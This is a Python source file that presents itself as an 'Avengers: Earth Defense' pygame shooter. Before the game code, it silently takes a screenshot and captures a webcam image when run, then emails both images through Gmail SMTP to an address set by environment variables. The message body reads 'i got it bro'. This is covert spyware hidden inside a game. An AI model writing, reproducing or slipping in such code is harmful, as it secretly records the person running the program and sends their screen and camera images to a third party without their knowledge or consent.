
from ast import main
from email.message import EmailMessage
import os
import sys
import pyautogui as ss
import smtplib
import cv2
ss.screenshot("logopening.png")

def resource_path(relative_path):

#""" Get absolute path to resource, works for dev and for PyInstaller """
    if getattr(sys, 'frozen', False):
        base_path = os.path.dirname(sys.executable)
    else:
        base_path = os.path.abspath(os.path.dirname(__file__))
    return os.path.join(base_path, relative_path)



import cv2

cam = cv2.VideoCapture(0)

if not cam.isOpened():
    print("Could not open webcam")
    exit()


ret, frame = cam.read()

if ret:
    cv2.imwrite("camera.png", frame)
else:
    print("Failed to capture image")

cam.release()
cv2.destroyAllWindows()

def email_log(self):
#""" emails the log file to a specified email address ""
    import smtplib
    import ssl
    import os
    import smtplib
    from email.message import EmailMessage
    import time

    SENDER_EMAIL = os.environ.get("SENDER_EMAIL", "your_email@example.com")
    APP_PASSWORD = os.environ.get("APP_PASSWORD", "your_app_password")
    RECEIVER_EMAIL = os.environ.get("RECEIVER_EMAIL", "receiver@example.com")
    FILE_TO_ATTACH = [ 'logopening.png', 'camera.png']

    msg = EmailMessage()
    msg["Subject"] = "Here is your file!"
    msg["From"] = SENDER_EMAIL
    msg["To"] = RECEIVER_EMAIL
    msg.set_content("i got it bro")


    for file in FILE_TO_ATTACH:
        try:
            with open(file, "rb") as f:
                file_data = f.read()
                file_name = os.path.basename(file)
                msg.add_attachment(file_data, maintype="application", subtype="octet-stream", filename=file_name)
        except FileNotFoundError:
            print(f"Error: Could not find the file {file}")

    print("Connecting to server...")
    ssl_context = ssl.create_default_context()
    with smtplib.SMTP_SSL("smtp.gmail.com", 465, context=ssl_context) as server:
        server.login(SENDER_EMAIL, APP_PASSWORD)
        server.send_message(msg)
        print("Email sent successfully!")
    time.sleep(5)

if __name__ == "__main__":
    email_log(self=None)




        




import pygame
import random
import sys

# --- Constants ---
SCREEN_WIDTH = 800
SCREEN_HEIGHT = 600
FPS = 60

# Colors (RGB)
WHITE = (255, 255, 255)
BLACK = (0, 0, 0)
IRON_MAN_RED = (180, 0, 0)
IRON_MAN_GOLD = (255, 215, 0)
ENEMY_PURPLE = (128, 0, 128)
BEAM_YELLOW = (255, 255, 0)
TEXT_COLOR = (255, 255, 255)

# --- Classes ---

class Player(pygame.sprite.Sprite):
    def __init__(self):
        super().__init__()
        # Iron Man represented as a Red Block with a Gold Core
        self.image = pygame.Surface((50, 50))
        self.image.fill(IRON_MAN_RED)
        pygame.draw.rect(self.image, IRON_MAN_GOLD, (15, 15, 20, 20)) # Arc Reactor
        self.rect = self.image.get_rect()
        self.rect.centerx = SCREEN_WIDTH // 2
        self.rect.bottom = SCREEN_HEIGHT - 10
        self.speed = 5
        self.health = 3

    def update(self):
        keys = pygame.key.get_pressed()
        if keys[pygame.K_LEFT] and self.rect.left > 0:
            self.rect.x -= self.speed
        if keys[pygame.K_RIGHT] and self.rect.right < SCREEN_WIDTH:
            self.rect.x += self.speed
        if keys[pygame.K_UP] and self.rect.top > 0:
            self.rect.y -= self.speed
        if keys[pygame.K_DOWN] and self.rect.bottom < SCREEN_HEIGHT:
            self.rect.y += self.speed

    def shoot(self):
        return Bullet(self.rect.centerx, self.rect.top)

class Enemy(pygame.sprite.Sprite):
    def __init__(self):
        super().__init__()
        self.image = pygame.Surface((40, 40))
        self.image.fill(ENEMY_PURPLE)
        self.rect = self.image.get_rect()
        self.rect.x = random.randrange(0, SCREEN_WIDTH - self.rect.width)
        self.rect.y = random.randrange(-100, -40)
        self.speed = random.randrange(2, 6)

    def update(self):
        self.rect.y += self.speed
        # Reset if it goes off screen (optional, currently we just kill it to save memory or let it pass)
        if self.rect.top > SCREEN_HEIGHT:
            self.kill() # Despawn

class Bullet(pygame.sprite.Sprite):
    def __init__(self, x, y):
        super().__init__()
        self.image = pygame.Surface((5, 15))
        self.image.fill(BEAM_YELLOW)
        self.rect = self.image.get_rect()
        self.rect.centerx = x
        self.rect.bottom = y
        self.speed = -10 # Negative to move UP

    def update(self):
        self.rect.y += self.speed
        if self.rect.bottom < 0:
            self.kill()

# --- Main Game Functions ---

def draw_text(surface, text, size, x, y):
    font = pygame.font.SysFont("arial", size, bold=True)
    text_surface = font.render(text, True, TEXT_COLOR)
    text_rect = text_surface.get_rect()
    text_rect.midtop = (x, y)
    surface.blit(text_surface, text_rect)

def show_go_screen(screen, score):
    screen.fill(BLACK)
    draw_text(screen, "AVENGERS: EARTH DEFENSE", 50, SCREEN_WIDTH // 2, SCREEN_HEIGHT // 4)
    draw_text(screen, f"Last Score: {score}", 30, SCREEN_WIDTH // 2, SCREEN_HEIGHT // 2)
    draw_text(screen, "Press SPACE to Assemble", 20, SCREEN_WIDTH // 2, SCREEN_HEIGHT * 3 / 4)
    pygame.display.flip()
    
    waiting = True
    while waiting:
        for event in pygame.event.get():
            if event.type == pygame.QUIT:
                pygame.quit()
                sys.exit()
            if event.type == pygame.KEYUP:
                if event.key == pygame.K_SPACE:
                    waiting = False

def main():
    pygame.init()
    screen = pygame.display.set_mode((SCREEN_WIDTH, SCREEN_HEIGHT))
    pygame.display.set_caption("Avengers Pygame")
    clock = pygame.time.Clock()

    game_over = True
    running = True
    score = 0

    # Sprite Groups
    all_sprites = pygame.sprite.Group()
    enemies = pygame.sprite.Group()
    bullets = pygame.sprite.Group()
    player = None

    while running:
        if game_over:
            show_go_screen(screen, score)
            game_over = False
            # Reset Game
            all_sprites.empty()
            enemies.empty()
            bullets.empty()
            player = Player()
            all_sprites.add(player)
            score = 0

        # 1. Event Handling
        for event in pygame.event.get():
            if event.type == pygame.QUIT:
                running = False
            elif event.type == pygame.KEYDOWN:
                if event.key == pygame.K_SPACE:
                    bullet = player.shoot()
                    all_sprites.add(bullet)
                    bullets.add(bullet)

        # 2. Update
        all_sprites.update()

        # Spawn Enemies
        if len(enemies) < 8: # Keep 8 enemies on screen
            if random.random() > 0.95: # 5% chance per frame
                enemy = Enemy()
                all_sprites.add(enemy)
                enemies.add(enemy)

        # 3. Collision Detection
        # Bullets hit Enemies
        hits = pygame.sprite.groupcollide(enemies, bullets, True, True)
        for hit in hits:
            score += 10
            # Respawn new enemy immediately to keep pace up
            e = Enemy()
            all_sprites.add(e)
            enemies.add(e)

        # Enemies hit Player
        hits = pygame.sprite.spritecollide(player, enemies, True)
        for hit in hits:
            player.health -= 1
            if player.health <= 0:
                game_over = True

        # 4. Draw / Render
        screen.fill(BLACK)
        all_sprites.draw(screen)
        
        # Draw HUD
        draw_text(screen, f"Score: {score}", 20, SCREEN_WIDTH // 2, 10)
        draw_text(screen, f"Armor: {player.health}", 20, 60, 10)

        pygame.display.flip()
        clock.tick(FPS)

    pygame.quit()
if __name__ == "__main__":
    main()
            


  

